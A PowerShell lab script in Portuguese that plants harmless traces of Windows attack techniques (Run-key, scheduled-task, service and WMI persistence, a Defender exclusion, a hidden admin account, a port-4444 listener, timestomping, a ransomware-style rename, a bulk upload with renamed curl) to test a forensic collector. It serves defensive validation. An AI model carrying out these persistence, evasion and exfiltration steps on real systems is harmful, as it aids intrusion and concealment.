<#
.SYNOPSIS
  Simula, de forma INOFENSIVA, técnicas de ataque comuns em Windows para validar
  se a coleta do pentefino-forense as revela.

.DESCRIPTION
  Todos os rastros levam o marcador PentefinoLab / PENTEFINO-LAB. Nenhum cenário baixa
  nada da internet nem executa código malicioso: são só os vestígios que um atacante
  deixaria. Desfaça tudo com limpar.ps1 (ou reverta o snapshot da VM).

  Execute SOMENTE em VM de laboratório, num PowerShell aberto como administrador:
    powershell -ExecutionPolicy Bypass -File .\simular.ps1 -EstouNoLaboratorio
#>
param([switch]$EstouNoLaboratorio)

$ErrorActionPreference = 'Stop'
if (-not $EstouNoLaboratorio) {
    Write-Host 'Este script altera o sistema. Execute apenas em VM de laboratório:'
    Write-Host '  powershell -ExecutionPolicy Bypass -File .\simular.ps1 -EstouNoLaboratorio'
    exit 1
}
$admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $admin) { Write-Host 'Execute num PowerShell aberto como administrador.'; exit 1 }

$estadoArq = "$env:ProgramData\pentefino-lab-estado.json"
$estado = @{}
$pasta = "$env:PUBLIC\pentefino-lab"
New-Item -ItemType Directory -Force -Path $pasta | Out-Null

function Cenario($id, $descricao, [scriptblock]$acao) {
    try { & $acao; Write-Host "  [ok]    $id $descricao" }
    catch { Write-Host "  [falhou] $id $descricao : $($_.Exception.Message)" -ForegroundColor Yellow }
}

Write-Host '== Simulando cenários (marcador PentefinoLab) =='

# W1. Ferramenta deixada em pasta pública (T1074.001)
Cenario 'W1' "arquivo em $pasta" {
    Set-Content -Path "$pasta\payload.ps1" -Value "# PENTEFINO-LAB cenario W1`nWrite-Output 'inofensivo'" -Encoding UTF8
}

# W2. Persistência por chave Run (T1547.001)
Cenario 'W2' 'chave HKLM\...\Run\PentefinoLab' {
    New-ItemProperty -Path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'PentefinoLab' -Force `
        -Value "powershell.exe -WindowStyle Hidden -File `"$pasta\payload.ps1`"" | Out-Null
}

# W3. Persistência por tarefa agendada (T1053.005)
Cenario 'W3' 'tarefa agendada PentefinoLab' {
    $acao = New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c echo PENTEFINO-LAB'
    $gatilho = New-ScheduledTaskTrigger -Daily -At '03:00'
    Register-ScheduledTask -TaskName 'PentefinoLab' -Action $acao -Trigger $gatilho -Description 'PENTEFINO-LAB cenario W3' -Force | Out-Null
}

# W4. Serviço novo com binário fora do System32 (T1543.003). Não é iniciado.
Cenario 'W4' 'serviço PentefinoLab (gera evento 7045)' {
    New-Service -Name 'PentefinoLab' -DisplayName 'PentefinoLab Update' -StartupType Manual `
        -BinaryPathName "$pasta\atualizador.exe" -Description 'PENTEFINO-LAB cenario W4' | Out-Null
}

# W5. PowerShell com comando codificado (T1059.001 / T1027), visível no evento 4104
Cenario 'W5' 'PowerShell -EncodedCommand (evento 4104)' {
    $k = 'HKLM:\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging'
    $estado.ScriptBlockLoggingExistia = Test-Path $k
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name EnableScriptBlockLogging -Value 1 -Type DWord
    $cmd = "Write-Output 'PENTEFINO-LAB-W5 comando codificado'"
    $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
    & powershell.exe -NoProfile -EncodedCommand $enc | Out-Null
}

# W6. Exclusão adicionada ao Microsoft Defender (T1562.001)
Cenario 'W6' 'exclusão C:\PentefinoLab no Defender' {
    if (-not (Get-Command Add-MpPreference -ErrorAction SilentlyContinue)) { throw 'Defender não disponível' }
    Add-MpPreference -ExclusionPath 'C:\PentefinoLab'
}

# W7. Porta em escuta, como backdoor (T1571)
Cenario 'W7' 'processo escutando em 127.0.0.1:4444' {
    $script = '$l=[Net.Sockets.TcpListener]::new([Net.IPAddress]::Loopback,4444);$l.Start();Start-Sleep 86400'
    $p = Start-Process powershell.exe -ArgumentList '-NoProfile','-WindowStyle','Hidden','-Command',$script -PassThru
    $estado.PidW7 = $p.Id
    Start-Sleep 3
}

# W8. Persistência por assinatura de evento WMI (T1546.003). O filtro nunca dispara (Hour = 99).
Cenario 'W8' 'assinatura WMI PentefinoLab' {
    $ns = 'root\subscription'
    $filtro = Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{
        Name = 'PentefinoLab'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'
        Query = "SELECT * FROM __InstanceModificationEvent WITHIN 3600 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 99" }
    $consumidor = Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{
        Name = 'PentefinoLab'; CommandLineTemplate = 'cmd.exe /c echo PENTEFINO-LAB' }
    Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{ Filter = $filtro; Consumer = $consumidor } | Out-Null
}

# W9. Conta local nova no grupo Administradores (T1136.001)
Cenario 'W9' 'conta labpentefino no grupo Administradores' {
    $senha = ConvertTo-SecureString ([Guid]::NewGuid().ToString() + 'Aa1!') -AsPlainText -Force
    New-LocalUser -Name 'labpentefino' -Password $senha -Description 'PENTEFINO-LAB cenario W9' | Out-Null
    Add-LocalGroupMember -SID 'S-1-5-32-544' -Member 'labpentefino'
}

# W10. Consulta DNS a domínio suspeito (T1071.004)
Cenario 'W10' 'consulta DNS a pentefino-lab.example.com' {
    Resolve-DnsName 'pentefino-lab.example.com' -ErrorAction SilentlyContinue | Out-Null
}

# W11. Tentativas de login com falha (T1110), visíveis no evento 4625
Cenario 'W11' 'falhas de login de labpentefino-falso (evento 4625)' {
    # Liga a auditoria de falhas de logon pelo GUID da subcategoria (independe do idioma do Windows).
    $antes = (& auditpol /get /subcategory:'{0CCE9215-69AE-11D9-BED3-505054503030}' /r | ConvertFrom-Csv).'Inclusion Setting'
    $estado.AuditoriaLogonAntes = $antes
    & auditpol /set /subcategory:'{0CCE9215-69AE-11D9-BED3-505054503030}' /failure:enable | Out-Null
    # O erro 1326 (usuário ou senha incorretos) é justamente o resultado esperado.
    $ErrorActionPreference = 'Continue'
    1..3 | ForEach-Object { cmd.exe /c "net use \\127.0.0.1\IPC$ /user:labpentefino-falso senha-errada >nul 2>&1" }
}

# W12. Ferramenta executada e apagada em seguida (T1070.004): o rastro fica no diário USN
Cenario 'W12' "programa criado, executado e apagado em $pasta" {
    $exe = "$pasta\pentefino-lab-apagado.exe"
    Copy-Item "$env:SystemRoot\System32\whoami.exe" $exe
    & $exe | Out-Null
    Start-Sleep -Seconds 2
    Remove-Item $exe -Force
}

# W13. Documento aberto pelo usuário (atalho na pasta Recent), como num acesso a dados antes de um vazamento
Cenario 'W13' 'atalho recente para documento-lab.txt' {
    Set-Content -Path "$pasta\documento-lab.txt" -Value 'PENTEFINO-LAB cenario W13' -Encoding UTF8
    $recent = "$env:APPDATA\Microsoft\Windows\Recent"
    New-Item -ItemType Directory -Force -Path $recent | Out-Null
    $atalho = (New-Object -ComObject WScript.Shell).CreateShortcut("$recent\PENTEFINO-LAB documento-lab.lnk")
    $atalho.TargetPath = "$pasta\documento-lab.txt"
    $atalho.Save()
}

# W14. Download de ferramenta pelo navegador (T1105): histórico do Chrome num perfil de laboratório
Cenario 'W14' 'histórico do Chrome com download de ferramenta-lab.exe' {
    $py = (Get-Command python, python3, py -ErrorAction SilentlyContinue | Select-Object -First 1).Source
    if (-not $py) { throw 'python não encontrado (cenário opcional)' }
    $hist = "$env:SystemDrive\Users\pentefino-lab-perfil\AppData\Local\Google\Chrome\User Data\Default\History"
    & $py "$PSScriptRoot\..\gerar_historico.py" --chrome $hist --destino "$pasta\ferramenta-lab.exe" | Out-Null
    if (-not (Test-Path $hist)) { throw 'o histórico não foi criado' }
}

# W15. Script deixado na pasta do site (T1505.003). O arquivo só imprime um texto.
Cenario 'W15' 'script pentefino-lab.aspx em C:\inetpub\wwwroot' {
    $site = "$env:SystemDrive\inetpub\wwwroot"
    if (-not (Test-Path $site)) {
        New-Item -ItemType Directory -Force $site | Out-Null
        Set-Content -Path "$site\.pentefino-lab-criada" -Value ''
    }
    Set-Content -Path "$site\pentefino-lab.aspx" -Value '<%-- PENTEFINO-LAB cenario W15 --%><% Response.Write("inofensivo") %>'
}

# W16. Datas adulteradas (T1070.006): o programa novo recebe datas de 2019, como se sempre tivesse estado ali.
# SetCreationTimeUtc troca só o $STANDARD_INFORMATION; o $FILE_NAME guarda a criação verdadeira.
Cenario 'W16' "programa com datas trocadas para 2019 em $pasta" {
    $exe = "$pasta\pentefino-lab-datas.exe"
    Copy-Item "$env:SystemRoot\System32\whoami.exe" $exe
    $antiga = [datetime]::new(2019, 3, 1, 10, 0, 0, [DateTimeKind]::Utc)
    [IO.File]::SetCreationTimeUtc($exe, $antiga)
    [IO.File]::SetLastWriteTimeUtc($exe, $antiga)
    [IO.File]::SetLastAccessTimeUtc($exe, $antiga)
}

# W17. Cifragem em massa (T1486): 300 arquivos de teste, criados aqui mesmo, ganham a extensão .pentefinolab,
# e uma nota aparece em cada pasta. Nenhum arquivo é cifrado e nada fora de $pasta é tocado.
Cenario 'W17' "300 arquivos de teste renomeados para .pentefinolab em $pasta\cifragem" {
    $tipos = '.docx', '.xlsx', '.pdf', '.jpg', '.sql'
    foreach ($p in 1..12) {
        $dir = "$pasta\cifragem\setor$p"
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        foreach ($i in 1..25) {
            Set-Content -Path "$dir\arquivo$i$($tipos[$i % 5])" -Value 'PENTEFINO-LAB cenario W17'
        }
    }
    Start-Sleep -Seconds 2
    Get-ChildItem "$pasta\cifragem" -Recurse -File | ForEach-Object { Rename-Item -LiteralPath $_.FullName -NewName ($_.Name + '.pentefinolab') }
    foreach ($p in 1..12) {
        Set-Content -Path "$pasta\cifragem\setor$p\LEIA-ME-PENTEFINO-LAB.txt" -Value 'PENTEFINO-LAB cenario W17: isto é um teste, nenhum arquivo foi cifrado.'
    }
}

# W18. Envio volumoso por programa em pasta pública (T1041), registrado pelo SRUM. Opcional: precisa de outra
# máquina do laboratório recebendo, porque o SRUM não conta o tráfego da máquina para ela mesma. Na outra máquina:
#   python3 -m http.server não aceita envio; use  nc -l 8099 > /dev/null  (Linux) e defina aqui, antes de rodar:
#   $env:PENTEFINO_LAB_DESTINO = 'http://192.168.56.20:8099/'
# O arquivo enviado tem só zeros. Cenário ainda não exercitado em VM: confira o resultado antes de contar com ele.
Cenario 'W18' 'envio de 150 MB por pentefino-lab-envio.exe (SRUM)' {
    if (-not $env:PENTEFINO_LAB_DESTINO) { throw 'defina PENTEFINO_LAB_DESTINO com o endereço de outra máquina do laboratório (cenário opcional)' }
    $curl = "$env:SystemRoot\System32\curl.exe"
    if (-not (Test-Path $curl)) { throw 'curl.exe não encontrado (cenário opcional)' }
    $exe = "$pasta\pentefino-lab-envio.exe"
    Copy-Item $curl $exe
    $carga = "$pasta\carga-lab.bin"
    $f = [IO.File]::Create($carga); $f.SetLength(150MB); $f.Close()
    & $exe --silent --max-time 300 --data-binary "@$carga" $env:PENTEFINO_LAB_DESTINO | Out-Null
    Remove-Item $carga -Force
    # O SRUM grava no banco de hora em hora; reiniciar o serviço de diagnóstico força a gravação.
    Restart-Service -Name DPS -Force
    Start-Sleep -Seconds 5
}

$estado | ConvertTo-Json | Set-Content -Path $estadoArq -Encoding UTF8
Write-Host ''
Write-Host 'Pronto. Agora rode a coleta (perfil completo) e depois: python3 lab\conferir.py <coleta.zip>'
